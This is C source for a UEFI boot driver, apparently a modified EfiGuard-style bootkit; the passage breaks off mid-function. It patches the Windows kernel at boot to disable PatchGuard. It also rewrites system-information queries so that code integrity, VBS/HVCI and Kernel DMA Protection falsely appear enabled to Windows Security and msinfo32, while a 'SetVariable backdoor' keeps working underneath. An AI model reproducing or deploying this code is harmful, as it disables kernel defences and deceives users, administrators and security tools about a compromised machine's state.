#include "EfiMirageDxe.h"

#include <Library/BaseMemoryLib.h>


// Global kernel patch status information.
//
// The justification for statically allocating these ~8KB is that this buffer will be accessible during both contexts of winload.efi. Winload has two
// runtime contexts: the real mode firmware context (= 1), in which EFI services are accessible, and the protected mode application context (= 0),
// which has its own GDT, IDT and paging levels and which is used to set up the NT environment and enable virtual addressing. Winload switches between
// the two with BlpArchSwitchContext() when needed. Because we cannot allocate memory in protected mode (e.g. in PatchNtoskrnl), and any memory
// allocated in real mode (e.g. in PatchWinload) will need address translation on later access, this is by far the simplest solution
// because it allows the buffer to be accessed from both contexts at all stages of driver execution.
KERNEL_PATCH_INFORMATION gKernelPatchInfo;


// Signature for nt!KeInitAmd64SpecificState
// This function is present in all x64 kernels since Vista. It generates a #DE due to 32 bit idiv quotient overflow.
STATIC CONST UINT8 SigKeInitAmd64SpecificState[] = {
	0xF7, 0xD9,					// neg ecx
	0x45, 0x1B, 0xC0,			// sbb r8d, r8d
	0x41, 0x83, 0xE0, 0xEE,		// and r8d, 0FFFFFFEEh
	0x41, 0x83, 0xC0, 0x11,		// add r8d, 11h
	0xD1, 0xCA,					// ror edx, 1
	0x8B, 0xC2,					// mov eax, edx
	0x99,						// cdq
	0x41, 0xF7, 0xF8			// idiv r8d
};

// Signature for nt!KiVerifyScopesExecute
// This function is present since Windows 8.1 and is responsible for executing all functions in the KiVerifyXcptRoutines array.
// One of these functions, KiVerifyXcpt15, will indirectly initialize a PatchGuard context from its exception handler.
STATIC CONST UINT8 SigKiVerifyScopesExecute[] = {
	0x83, 0xCC, 0xCC, 0x00,										// and d/qword ptr [REG+XX], 0
	0x48, 0xB8, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFE	// mov rax, 0FEFFFFFFFFFFFFFFh
};

// Signature for nt!KiMcaDeferredRecoveryService
// This function is present since Windows 8.1 and bugchecks the system with bugcode 0x109 after zeroing registers.
// It is called by KiScanQueues and KiSchedulerDpc, two PatchGuard DPCs which may be queued from various unrelated kernel functions.
STATIC CONST UINT8 SigKiMcaDeferredRecoveryService[] = {
	0x33, 0xC0,												// xor eax, eax
	0x8B, 0xD8,												// mov ebx, eax
	0x8B, 0xF8,												// mov edi, eax
	0x8B, 0xE8,												// mov ebp, eax
	0x4C, 0x8B, 0xD0										// mov r10, rax
};

// Signature for nt!KiSwInterrupt
// This function is present since Windows 10 and is the interrupt handler for int 20h.
// This interrupt is a spurious interrupt on older versions of Windows, and does nothing useful on Windows 10.
// If int 20h is issued from kernel mode, the PatchGuard verification routine KiSwInterruptDispatch is called.
STATIC CONST UINT8 SigKiSwInterrupt[] = {
	0xFB,													// sti
	0x48, 0x8D, 0xCC, 0xCC,									// lea REG, [REG-XX]
	0xE8, 0xCC, 0xCC, 0xCC, 0xCC,							// call KiSwInterruptDispatch
	0xFA													// cli
};
STATIC CONST UINTN SigKiSwInterruptCallOffset = 5, SigKiSwInterruptCliOffset = 10;

// Signature for nt!SeCodeIntegrityQueryInformation, called through NtQuerySystemInformation(SystemCodeIntegrityInformation).
// This function has actually existed since Vista in various forms, sometimes (8/8.1/early 10) inlined in ExpQuerySystemInformation.
// This signature is only for the Windows 10 RS3+ version. I could add more signatures but this is a pretty superficial patch anyway.
STATIC CONST UINT8 SigSeCodeIntegrityQueryInformation[] = {
	0x48, 0x83, 0xEC,										// sub rsp, XX
	0xCC, 0x48, 0x83, 0x3D, 0xCC, 0xCC, 0xCC, 0xCC, 0x00,	// cmp ds:qword_xxxx, 0
	0x4D, 0x8B, 0xC8,										// mov r9, r8
	0x4C, 0x8B, 0xD1,										// mov r10, rcx
	0x74, 0xCC												// jz XX
};

// Preserve the query's exact 8-byte length contract and its optional return-length pointer.
// Non-conforming requests return STATUS_INFO_LENGTH_MISMATCH and report the required length.
STATIC CONST UINT8 SeCodeIntegrityQueryInformationPatchTemplate[] = {
	0x83, 0xFA, 0x08, 0x75, 0x20,						// cmp edx, 8; jne mismatch
	0x48, 0x85, 0xC9, 0x74, 0x1B,						// test rcx, rcx; jz mismatch
	0x83, 0x39, 0x08, 0x75, 0x16,						// cmp dword ptr [rcx], 8; jne mismatch
	0x4D, 0x85, 0xC0, 0x74, 0x07,						// test r8, r8; jz write_options
	0x41, 0xC7, 0x00, 0x08, 0x00, 0x00, 0x00,	// mov dword ptr [r8], 8
	0xC7, 0x41, 0x04, 0xCC, 0xCC, 0xCC, 0xCC,	// mov dword ptr [rcx+4], <options>
	0x31, 0xC0, 0xC3,								// xor eax, eax; ret
	0x4D, 0x85, 0xC0, 0x74, 0x07,						// mismatch: test r8, r8; jz status
	0x41, 0xC7, 0x00, 0x08, 0x00, 0x00, 0x00,	// mov dword ptr [r8], 8
	0xB8, 0x04, 0x00, 0x00, 0xC0, 0xC3		// mov eax, STATUS_INFO_LENGTH_MISMATCH; ret
};
#define SECI_OPTIONS_IMMEDIATE_OFFSET 30

// Code integrity options as reported by a stock Windows 11 24H2+ machine:
// ENABLED | UMCI_ENABLED | WHQL_ENFORCEMENT | WHQL_AUDITMODE. The HVCI bits are added on top.
#define SECI_OPTIONS_BASE 0x0000C005
#define SECI_OPTIONS_HVCI_STRICT 0x00003400	// KMCI_ENABLED | KMCI_STRICTMODE | IUM_ENABLED
#define SECI_OPTIONS_HVCI_AUDIT 0x00002C00	// KMCI_ENABLED | KMCI_AUDITMODE | IUM_ENABLED


//
// Signature for the SystemIsolatedUserModeInformation (0xA5) case in nt!ExpQuerySystemInformation.
// The compiler moves the returned-length local when it changes the function's stack frame.
// Leave the kernel's buffer-length and error handling intact; only replace the success path.
STATIC CONST UINT8 SigIsolatedUserModeQueryCase[] = {
	0xC7, 0x44, 0x24, 0xCC, 0x10, 0x00, 0x00, 0x00,		// mov dword ptr [rsp+local], 0x10
	0x41, 0x83, 0xFE, 0x10,								// cmp r14d, 0x10
	0x74, 0xCC,											// je case body
	0x4D, 0x85, 0xFF,									// test r15, r15
	0x0F, 0x84, 0xCC, 0xCC, 0xCC, 0xCC,					// je buffer too small
	0x41, 0xC7, 0x07, 0x10, 0x00, 0x00, 0x00,			// mov dword ptr [r15], 0x10
	0xE9, 0xCC, 0xCC, 0xCC, 0xCC							// jmp buffer too small
};

// The success path ends by copying its 16-byte local to the caller and jumping to the shared
// status/returned-length handler. Its local moves with the stack frame; that handler moves too.
STATIC CONST UINT8 SigIsolatedUserModeQueryTail[] = {
	0x0F, 0x28, 0x84, 0x24, 0xCC, 0xCC, 0xCC, 0xCC,	// movaps xmm0, [rsp+local]
	0xF3, 0x0F, 0x7F, 0x07,							// movdqu [rdi], xmm0
	0xE9, 0xCC, 0xCC, 0xCC, 0xCC						// jmp shared handler
};

STATIC BOOLEAN gVbsQueryPatched = FALSE;

// rdi = caller's buffer. The original case still sets the returned length and status.
// Only the success branch writes the measured Windows 11 Secure Kernel/HVCI flags.
STATIC CONST UINT8 IsolatedUserModeStub[] = {
	0xB8, 0x37, 0x10, 0x01, 0x00,						// mov eax, 0x00011037
	0x48, 0x89, 0x07,									// mov qword ptr [rdi], rax
	0x33, 0xC0,											// xor eax, eax
	0x48, 0x89, 0x47, 0x08,							// mov qword ptr [rdi+8], rax
	0xE9, 0x00, 0x00, 0x00, 0x00						// jmp original shared handler
};
#define ISOLATED_USER_MODE_VALUE_OFFSET 1

//
// The SystemHypervisorInformation query (0x5B) copies a byte that is 0x04 on a machine where VBS
// was launched. Patching the byte's source does not survive kernel initialisation (it lives in a
// page that is written during init), so the load is replaced with an immediate instead:
//   mov al, [rip+disp32] ; mov [rsp+3], al   ->   mov byte ptr [rsp+3], 4 ; nop x5
//
STATIC CONST UINT8 SigHypervisorInformationVbsByte[] = {
	0x8A, 0x05, 0xCC, 0xCC, 0xCC, 0xCC,		// mov al, byte ptr [rip+disp32]
	0x88, 0x44, 0x24, 0x03					// mov byte ptr [rsp+3], al
};

STATIC CONST UINT8 HypervisorInformationVbsBytePatch[] = {
	0xC6, 0x44, 0x24, 0x03, 0x04,			// mov byte ptr [rsp+3], 4
	0x90, 0x90, 0x90, 0x90, 0x90			// nop
};

STATIC
EFI_STATUS
EFIAPI
FindHypervisorInformationPatch(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	OUT UINT8** Found
	)
{
	VOID* Match = NULL;
	CONST EFI_STATUS Status = FindUniquePattern(SigHypervisorInformationVbsByte, 0xCC,
		sizeof(SigHypervisorInformationVbsByte), ImageBase + PageSection->VirtualAddress,
		PageSection->SizeOfRawData, &Match);
	if (!EFI_ERROR(Status))
		*Found = (UINT8*)Match;
	return Status;
}

STATIC
VOID
EFIAPI
ApplyHypervisorInformationPatch(
	IN CONST UINT8* ImageBase,
	IN UINT8* Found
	)
{
	CopyWpMem(Found, HypervisorInformationVbsBytePatch, sizeof(HypervisorInformationVbsBytePatch));
	PRINT_KERNEL_PATCH_MSG(L"    Patched SystemHypervisorInformation(0x5B) [RVA: 0x%X].\r\n",
		(UINT32)(Found - ImageBase));
}

//
// Kernel DMA Protection is exposed through SystemDmaProtectionInformation (0xA9), whose first
// byte says whether the firmware advertised DMA remapping (DMAR/IVRS). Every branch of the query
// funnels into one memcpy, so the call is redirected to a stub that sets the first source byte to
// 1 and then jumps to the original memcpy. Registers and control flow are untouched, and the stub
// lives in the int3 padding after the query function rather than in an arbitrary code cave.
//
STATIC CONST UINT8 SigDmaCopyCall[] = {
	0xE8, 0xCC, 0xCC, 0xCC, 0xCC,					// call memcpy
	0xEB, 0x0B,										// jmp +0x0B
	0x8B, 0xD8,										// mov ebx, eax
	0x48, 0x8B, 0x74, 0x24, 0x28					// mov rsi, [rsp+0x28]
};

STATIC CONST UINT8 DmaStub[] = {
	0xC6, 0x02, 0x01,								// mov byte ptr [rdx], 1
	0xE9, 0x00, 0x00, 0x00, 0x00					// jmp memcpy
};

// msinfo32 and the Windows Security UI ask for SystemDmaGuardPolicyInformation (0xCA) and treat
// a first byte of 1 as "Kernel DMA Protection: On". The query copies the helper's result byte;
// the load is replaced with an immediate so every caller sees 1, regardless of its stack offset.
STATIC CONST UINT8 SigDmaGuardPolicyByte[] = {
	0x8A, 0x84, 0x24, 0xCC, 0xCC, 0xCC, 0xCC,	// mov al, [rsp+local]
	0x88, 0x07,										// mov [rdi], al
	0xE9											// jmp ...
};

STATIC CONST UINT8 DmaGuardPolicyPatch[] = {
	0xB0, 0x01, 0x90, 0x90, 0x90, 0x90, 0x90		// mov al, 1; nop x5
};

STATIC
EFI_STATUS
EFIAPI
FakeDmaProtectionAvailable(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER PageSection
	)
{
	VOID* Found = NULL;
	CONST UINT8* CONST Base = ImageBase + PageSection->VirtualAddress;
	CONST UINT32 Size = PageSection->SizeOfRawData;
	CONST EFI_STATUS Status = FindUniquePattern(SigDmaCopyCall, 0xCC, sizeof(SigDmaCopyCall),
										Base, Size, &Found);
	if (EFI_ERROR(Status))
	{
		return Status;
	}

	UINT8* CONST CopyCall = (UINT8*)Found;

	VOID* GuardFound = NULL;
	CONST EFI_STATUS GuardStatus = FindUniquePattern(SigDmaGuardPolicyByte, 0xCC,
											sizeof(SigDmaGuardPolicyByte), Base, Size, &GuardFound);
	if (EFI_ERROR(GuardStatus))
	{
		return GuardStatus;
	}
	UINT8* CONST GuardByte = (UINT8*)GuardFound;

	// The 0xCA case lives in ExpQuerySystemInformation; the 0xA9 copy is in its own helper.
	VOID* QueryCase = NULL;
	CONST EFI_STATUS QueryStatus = FindUniquePattern(SigIsolatedUserModeQueryCase, 0xCC,
		sizeof(SigIsolatedUserModeQueryCase), Base, Size, &QueryCase);
	if (EFI_ERROR(QueryStatus))
		return QueryStatus;
	UINT8* CONST QueryFunction = FindFunctionStart(ImageBase, NtHeaders, QueryCase);
	UINT8* CONST CopyFunction = FindFunctionStart(ImageBase, NtHeaders, CopyCall);
	if (QueryFunction == NULL || CopyFunction == NULL || CopyFunction == QueryFunction ||
		FindFunctionStart(ImageBase, NtHeaders, GuardByte) != QueryFunction ||
		FindFunctionStart(ImageBase, NtHeaders,
			GuardByte + sizeof(DmaGuardPolicyPatch) - 1) != QueryFunction ||
		FindFunctionStart(ImageBase, NtHeaders,
			CopyCall + sizeof(SigDmaCopyCall) - 1) != CopyFunction)
		return EFI_UNSUPPORTED;

	INT32 CopyRel = 0;
	CopyMem(&CopyRel, CopyCall + 1, sizeof(CopyRel));
	CONST INT64 MemcpyRva = (INT64)(CopyCall - ImageBase) + 5 + CopyRel;
	if (MemcpyRva < 0 || (UINT64)MemcpyRva >= HEADER_FIELD(NtHeaders, SizeOfImage))
		return EFI_UNSUPPORTED;
	UINT8* CONST Memcpy = (UINT8*)ImageBase + MemcpyRva;

	// The stub goes into the int3 padding immediately after the query function, within 0x400
	// bytes of the call. Scanning forward keeps it out of unrelated padding elsewhere in PAGE.
	UINT8* Cave = NULL;
	UINTN Run = 0;
	CONST UINTN Start = (UINTN)(CopyCall - Base) + sizeof(SigDmaCopyCall);
	CONST UINTN Limit = MIN(Start + (UINTN)0x400, Size);
	for (UINTN i = Start; i < Limit; ++i)
	{
		if (Base[i] == 0xCC)
		{
			if (++Run == sizeof(DmaStub))
			{
				Cave = (UINT8*)Base + i + 1 - sizeof(DmaStub);
				break;
			}
		}
		else
		{
			Run = 0;
		}
	}
	if (Cave == NULL)
	{
		return EFI_NOT_FOUND;
	}

	UINT8 Stub[sizeof(DmaStub)];
	CopyMem(Stub, DmaStub, sizeof(Stub));
	CONST INT32 JumpRel = (INT32)(Memcpy - (Cave + sizeof(Stub)));
	CopyMem(Stub + 4, &JumpRel, sizeof(JumpRel));
	CopyWpMem(Cave, Stub, sizeof(Stub));

	CONST INT32 CallRel = (INT32)(Cave - (CopyCall + 5));
	CopyWpMem(CopyCall + 1, &CallRel, sizeof(CallRel));
	CopyWpMem(GuardByte, DmaGuardPolicyPatch, sizeof(DmaGuardPolicyPatch));

	PRINT_KERNEL_PATCH_MSG(L"    Patched DMA queries (0xA9: 0x%X, 0xCA: 0x%X, stub: 0x%X).\r\n",
		(UINT32)(CopyCall - ImageBase), (UINT32)(GuardByte - ImageBase), (UINT32)(Cave - ImageBase));
	return EFI_SUCCESS;
}

//
// Patches the SystemIsolatedUserModeInformation query so VBS/HVCI appear enabled and running.
// Only the reported state changes; the kernel keeps behaving as if VBS were off, which is what
// lets the SetVariable backdoor keep working.
//
STATIC
EFI_STATUS
EFIAPI
FindIsolatedUserModeInformationPatch(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_SECTION_HEADER PageSection,
	OUT UINT8** Case,
	OUT UINT8** Success,
	OUT UINT8** Tail
	)
{
	CONST UINT8* Base = ImageBase + PageSection->VirtualAddress;
	CONST UINT32 Size = PageSection->SizeOfRawData;
	VOID* Found = NULL;
	EFI_STATUS Status = FindUniquePattern(SigIsolatedUserModeQueryCase, 0xCC,
		sizeof(SigIsolatedUserModeQueryCase), Base, Size, &Found);
	if (EFI_ERROR(Status))
		return Status;

	*Case = (UINT8*)Found;
	CONST UINTN CaseOffset = (UINTN)(*Case - Base);
	if ((INT8)(*Case)[13] < 0)
		return EFI_UNSUPPORTED;
	CONST UINTN SuccessOffset = CaseOffset + 14 + (*Case)[13];
	if (SuccessOffset < CaseOffset + sizeof(SigIsolatedUserModeQueryCase) ||
		SuccessOffset > Size || sizeof(IsolatedUserModeStub) > Size - SuccessOffset)
		return EFI_UNSUPPORTED;
	*Success = (UINT8*)Base + SuccessOffset;

	VOID* TailFound = NULL;
	CONST UINT32 SearchSize = (UINT32)MIN((UINTN)0x200, Size - SuccessOffset);
	if (SearchSize <= sizeof(SigIsolatedUserModeQueryTail))
		return EFI_NOT_FOUND;
	Status = FindUniquePattern(SigIsolatedUserModeQueryTail, 0xCC,
		sizeof(SigIsolatedUserModeQueryTail), *Success, SearchSize, &TailFound);
	if (EFI_ERROR(Status))
		return Status;
	*Tail = (UINT8*)TailFound;
	if (*Tail < *Success + sizeof(IsolatedUserModeStub))
		return EFI_UNSUPPORTED;
	return EFI_SUCCESS;
}

STATIC
VOID
EFIAPI
ApplyIsolatedUserModeInformationPatch(
	IN CONST UINT8* ImageBase,
	IN UINT8* Success,
	IN UINT8* Tail,
	IN UINT8 Mode
	)
{
	UINT8 Stub[sizeof(IsolatedUserModeStub)];
	CopyMem(Stub, IsolatedUserModeStub, sizeof(Stub));
	CONST UINT32 Value = Mode == 2 ? 0x00011033 : 0x00011037;	// audit clears HvciStrictMode
	CopyMem(Stub + ISOLATED_USER_MODE_VALUE_OFFSET, &Value, sizeof(Value));
	CONST INT32 JumpRel = (INT32)(Tail + 12 - (Success + sizeof(Stub)));
	CopyMem(Stub + sizeof(Stub) - sizeof(JumpRel), &JumpRel, sizeof(JumpRel));
	CopyWpMem(Success, Stub, sizeof(Stub));
	PRINT_KERNEL_PATCH_MSG(L"    Patched ExpQuerySystemInformation(A5) [RVA: 0x%X].\r\n",
		(UINT32)(Success - ImageBase));
}

//
// Defuses PatchGuard initialization routines before execution is transferred to the kernel.
// All code accessed here is located in the INIT and .text sections.
//
STATIC
EFI_STATUS
EFIAPI
DisablePatchGuard(
	IN CONST UINT8* ImageBase,
	IN PEFI_IMAGE_NT_HEADERS NtHeaders,
	IN PEFI_IMAGE_SECTION_HEADER InitSection,
	IN PEFI_IMAGE_SECTION_HEADER TextSection,
	IN UINT16 BuildNumber
	)
{
	UINT32 StartRva = InitSection->VirtualAddress;
	UINT32 SizeOfRawData = InitSection->SizeOfRawData;
	UINT8* StartVa = (UINT8*)ImageBase + StartRva;

	// Search for KeInitAmd64SpecificState
	PRINT_KERNEL_PATCH_MSG(L"\r\n== Searching for nt!KeInitAmd64SpecificState pattern in INIT ==\r\n");
	UINT8* KeInitAmd64SpecificStatePatternAddress = NULL;
	for (UINT8* Address = StartVa; Address < StartVa + SizeOfRawData - sizeof(SigKeInitAmd64SpecificState); ++Address)
	{
		if (CompareMem(Address, SigKeInitAmd64SpecificState, sizeof(SigKeInitAmd64SpecificState)) == 0 &&
			FindFunctionStart(ImageBase, NtHeaders, Address) != NULL)
		{
			KeInitAmd64SpecificStatePatternAddress = Address;
			PRINT_KERNEL_PATCH_MSG(L"    Found KeInitAmd64SpecificState pattern at 0x%llX.\r\n", (UINTN)KeInitAmd64SpecificStatePatternAddress);
			break;
		}
	}

	// Backtrack to function start
	UINT8* KeInitAmd64SpecificState = FindFunctionStart(ImageBase, NtHeaders, KeInitAmd64SpecificStatePatternAddress);
	if (KeInitAmd64SpecificState == NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Failed to find KeInitAmd64SpecificState%S.\r\n",
			(KeInitAmd64SpecificStatePatternAddress == NULL ? L" pattern" : L""));
		return EFI_NOT_FOUND;
	}

	// Search for CcInitializeBcbProfiler (Win 8+) / <HUGEFUNC> (Win Vista/7)
	// Most variables below use the 'CcInitializeBcbProfiler' name, which is not really accurate for Windows Vista/7 but close enough.
	// For debug prints, call the function "<HUGEFUNC>" instead if we're on Windows Vista/7. (seriously, it's fucking huge)
	CONST CHAR16* FuncName = BuildNumber >= 9200 ? L"CcInitializeBcbProfiler" : L"<HUGEFUNC>";
	PRINT_KERNEL_PATCH_MSG(L"== Disassembling INIT to find nt!%S ==\r\n", FuncName);
	UINT8* CcInitializeBcbProfilerPatternAddress = NULL;

	// On Windows Vista/7 we need to find the address of RtlPcToFileHeader, which will help identify HUGEFUNC as no other function calls this
	UINTN RtlPcToFileHeader = 0;
	if (BuildNumber < 9200)
	{
		RtlPcToFileHeader = (UINTN)GetProcedureAddress((UINTN)ImageBase, NtHeaders, "RtlPcToFileHeader");
		if (RtlPcToFileHeader == 0)
		{
			PRINT_KERNEL_PATCH_MSG(L"Failed to find RtlPcToFileHeader export.\r\n");
			return EFI_NOT_FOUND;
		}
	}

	// Initialize Zydis
	ZYDIS_CONTEXT Context;
	ZyanStatus Status = ZydisInit(NtHeaders, &Context);
	if (!ZYAN_SUCCESS(Status))
	{
		PRINT_KERNEL_PATCH_MSG(L"Failed to initialize disassembler engine.\r\n");
		return EFI_LOAD_ERROR;
	}

	Context.Length = SizeOfRawData;
	Context.Offset = 0;

	// Start decode loop
	while ((Context.InstructionAddress = (ZyanU64)(StartVa + Context.Offset),
			Status = ZydisDecoderDecodeFull(&Context.Decoder,
											(VOID*)Context.InstructionAddress,
											Context.Length - Context.Offset,
											&Context.Instruction,
											Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
	{
		if (!ZYAN_SUCCESS(Status))
		{
			Context.Offset++;
			continue;
		}

		if (BuildNumber < 9200)
		{
			// Windows Vista/7: check if this is 'call IMM'
			if (Context.Instruction.operand_count == 4 &&
				Context.Operands[0].type == ZYDIS_OPERAND_TYPE_IMMEDIATE && Context.Operands[0].imm.is_relative == ZYAN_TRUE &&
				Context.Instruction.mnemonic == ZYDIS_MNEMONIC_CALL)
			{
				// Check if this is 'call RtlPcToFileHeader'
				ZyanU64 OperandAddress = 0;
				if (ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[0], Context.InstructionAddress, &OperandAddress)) &&
					OperandAddress == RtlPcToFileHeader &&
					FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
				{
					CcInitializeBcbProfilerPatternAddress = (UINT8*)Context.InstructionAddress;
					PRINT_KERNEL_PATCH_MSG(L"    Found 'call RtlPcToFileHeader' at 0x%llX.\r\n", (UINTN)CcInitializeBcbProfilerPatternAddress);
					break;
				}
			}
		}
		else
		{
			// Windows 8+: check if this is 'mov [al|rax], 0x0FFFFF780000002D4' ; SharedUserData->KdDebuggerEnabled
			if ((Context.Instruction.operand_count == 2 && Context.Instruction.mnemonic == ZYDIS_MNEMONIC_MOV && Context.Operands[0].type == ZYDIS_OPERAND_TYPE_REGISTER) &&
				((Context.Operands[0].reg.value == ZYDIS_REGISTER_AL && Context.Operands[1].type == ZYDIS_OPERAND_TYPE_MEMORY &&
					(UINT64)(Context.Operands[1].mem.disp.value) == 0x0FFFFF780000002D4ULL) ||
				(Context.Operands[0].reg.value == ZYDIS_REGISTER_RAX && Context.Operands[1].type == ZYDIS_OPERAND_TYPE_IMMEDIATE &&
					Context.Operands[1].imm.value.u == 0x0FFFFF780000002D4ULL)) &&
				FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
			{
				CcInitializeBcbProfilerPatternAddress = (UINT8*)Context.InstructionAddress;
				PRINT_KERNEL_PATCH_MSG(L"    Found CcInitializeBcbProfiler pattern at 0x%llX.\r\n", (UINTN)CcInitializeBcbProfilerPatternAddress);
				break;
			}
		}

		Context.Offset += Context.Instruction.length;
	}

	// Backtrack to function start
	UINT8* CcInitializeBcbProfiler = FindFunctionStart(ImageBase, NtHeaders, CcInitializeBcbProfilerPatternAddress);
	if (CcInitializeBcbProfiler == NULL)
	{
		PRINT_KERNEL_PATCH_MSG(L"    Failed to find %S%S.\r\n",
			FuncName, (CcInitializeBcbProfilerPatternAddress == NULL ? L" pattern" : L""));
		return EFI_NOT_FOUND;
	}

	// Search for ExpLicenseWatchInitWorker (only exists on Windows >= 8)
	UINT8* ExpLicenseWatchInitWorker = NULL;
	if (BuildNumber >= 9200)
	{
		PRINT_KERNEL_PATCH_MSG(L"== Disassembling INIT to find nt!ExpLicenseWatchInitWorker ==\r\n");
		UINT8* ExpLicenseWatchInitWorkerPatternAddress = NULL;

		// Start decode loop
		Context.Offset = 0;
		while ((Context.InstructionAddress = (ZyanU64)(StartVa + Context.Offset),
				Status = ZydisDecoderDecodeFull(&Context.Decoder,
												(VOID*)Context.InstructionAddress,
												Context.Length - Context.Offset,
												&Context.Instruction,
												Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
		{
			if (!ZYAN_SUCCESS(Status))
			{
				Context.Offset++;
				continue;
			}

			// SharedUserData->KdDebuggerEnabled also appears elsewhere in INIT;
			// a second occurrence inside CcInitializeBcbProfiler is not another function.
			UINT8* CandidateFunction = NULL;
			if ((UINT8*)Context.InstructionAddress != CcInitializeBcbProfilerPatternAddress &&
				Context.Instruction.operand_count == 2 && Context.Instruction.mnemonic == ZYDIS_MNEMONIC_MOV &&
				Context.Operands[0].type == ZYDIS_OPERAND_TYPE_REGISTER && Context.Operands[0].reg.value == ZYDIS_REGISTER_AL &&
				Context.Operands[1].type == ZYDIS_OPERAND_TYPE_MEMORY && Context.Operands[1].mem.segment == ZYDIS_REGISTER_DS &&
				Context.Operands[1].mem.disp.value == (ZyanI64)0xFFFFF780000002D4ULL &&
				(CandidateFunction = FindFunctionStart(ImageBase, NtHeaders,
					(UINT8*)Context.InstructionAddress)) != NULL &&
				CandidateFunction != CcInitializeBcbProfiler)
			{
				ExpLicenseWatchInitWorkerPatternAddress = (UINT8*)Context.InstructionAddress;
				PRINT_KERNEL_PATCH_MSG(L"    Found ExpLicenseWatchInitWorker pattern at 0x%llX.\r\n", (UINTN)ExpLicenseWatchInitWorkerPatternAddress);
				break;
			}

			Context.Offset += Context.Instruction.length;
		}

		// Backtrack to function start
		ExpLicenseWatchInitWorker = FindFunctionStart(ImageBase, NtHeaders, ExpLicenseWatchInitWorkerPatternAddress);
		if (ExpLicenseWatchInitWorker == NULL)
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find ExpLicenseWatchInitWorker%S.\r\n",
				(ExpLicenseWatchInitWorkerPatternAddress == NULL ? L" pattern" : L""));
			return EFI_NOT_FOUND;
		}
	}

	// Search for KiVerifyScopesExecute (only exists on Windows >= 8.1)
	UINT8* KiVerifyScopesExecute = NULL;
	if (BuildNumber >= 9600)
	{
		PRINT_KERNEL_PATCH_MSG(L"== Searching for nt!KiVerifyScopesExecute pattern in INIT ==\r\n");
		UINT8* KiVerifyScopesExecutePatternAddress = NULL;
		CONST EFI_STATUS FindKiVerifyScopesExecuteStatus = FindPattern(SigKiVerifyScopesExecute,
																	0xCC,
																	sizeof(SigKiVerifyScopesExecute),
																	StartVa,
																	SizeOfRawData,
																	(VOID**)&KiVerifyScopesExecutePatternAddress);
		if (EFI_ERROR(FindKiVerifyScopesExecuteStatus))
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find KiVerifyScopesExecute pattern.\r\n");
			return EFI_NOT_FOUND;
		}
		PRINT_KERNEL_PATCH_MSG(L"    Found KiVerifyScopesExecute pattern at 0x%llX.\r\n", (UINTN)KiVerifyScopesExecutePatternAddress);

		// Backtrack to function start
		KiVerifyScopesExecute = FindFunctionStart(ImageBase, NtHeaders, KiVerifyScopesExecutePatternAddress);
		if (KiVerifyScopesExecute == NULL)
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find KiVerifyScopesExecute.\r\n");
			return EFI_NOT_FOUND;
		}
	}

	// Search for callers of KiMcaDeferredRecoveryService (only exists on Windows >= 8.1)
	UINT8* KiMcaDeferredRecoveryServiceCallers[2];
	ZeroMem((VOID*)KiMcaDeferredRecoveryServiceCallers, sizeof(KiMcaDeferredRecoveryServiceCallers));
	if (BuildNumber >= 9600)
	{
		StartRva = TextSection->VirtualAddress;
		SizeOfRawData = TextSection->SizeOfRawData;
		StartVa = (UINT8*)ImageBase + StartRva;

		// Search for KiMcaDeferredRecoveryService
		PRINT_KERNEL_PATCH_MSG(L"== Searching for nt!KiMcaDeferredRecoveryService pattern in .text ==\r\n");
		UINT8* KiMcaDeferredRecoveryService = NULL;
		for (UINT8* Address = StartVa; Address < StartVa + SizeOfRawData - sizeof(SigKiMcaDeferredRecoveryService); ++Address)
		{
			if (CompareMem(Address, SigKiMcaDeferredRecoveryService, sizeof(SigKiMcaDeferredRecoveryService)) == 0 &&
				FindFunctionStart(ImageBase, NtHeaders, Address) != NULL)
			{
				KiMcaDeferredRecoveryService = Address;
				PRINT_KERNEL_PATCH_MSG(L"    Found KiMcaDeferredRecoveryService pattern at 0x%llX.\r\n", (UINTN)KiMcaDeferredRecoveryService);
				break;
			}
		}

		if (KiMcaDeferredRecoveryService == NULL)
		{
			PRINT_KERNEL_PATCH_MSG(L"    Failed to find KiMcaDeferredRecoveryService.\r\n");
			return EFI_NOT_FOUND;
		}

		// Start decode loop
		Context.Length = SizeOfRawData;
		Context.Offset = 0;
		while ((Context.InstructionAddress = (ZyanU64)(StartVa + Context.Offset),
				Status = ZydisDecoderDecodeFull(&Context.Decoder,
												(VOID*)Context.InstructionAddress,
												Context.Length - Context.Offset,
												&Context.Instruction,
												Context.Operands)) != ZYDIS_STATUS_NO_MORE_DATA)
		{
			if (!ZYAN_SUCCESS(Status))
			{
				Context.Offset++;
				continue;
			}

			// Check if this is 'call KiMcaDeferredRecoveryService'
			ZyanU64 OperandAddress = 0;	
			if (Context.Instruction.mnemonic == ZYDIS_MNEMONIC_CALL &&
				ZYAN_SUCCESS(ZydisCalcAbsoluteAddress(&Context.Instruction, &Context.Operands[0], Context.InstructionAddress, &OperandAddress)) &&
				OperandAddress == (UINTN)KiMcaDeferredRecoveryService &&
				FindFunctionStart(ImageBase, NtHeaders, (UINT8*)Context.InstructionAddress) != NULL)
			{
				if (KiMcaDeferredRecoveryServiceCallers[0] == NULL)
				{
					KiMcaDeferredRecoveryServiceCallers[0] = (UINT8*)Context.InstructionAddress;
				}
				else if (KiMcaDeferredRecoveryServiceCallers[1] == NULL)
				{
					KiMcaDeferredRecoveryServiceCallers[1] = (UINT8*)Context.InstructionAddress;
					break;
				}
			}

			Context.Offset += Context.Instruction.length;
		}

		// Backtrack to function start
		KiMcaDeferredRecoveryServiceCallers[0] = FindFunctionStart(ImageBase, NtHeaders, KiMcaDeferredRecoveryServiceCallers[0]);
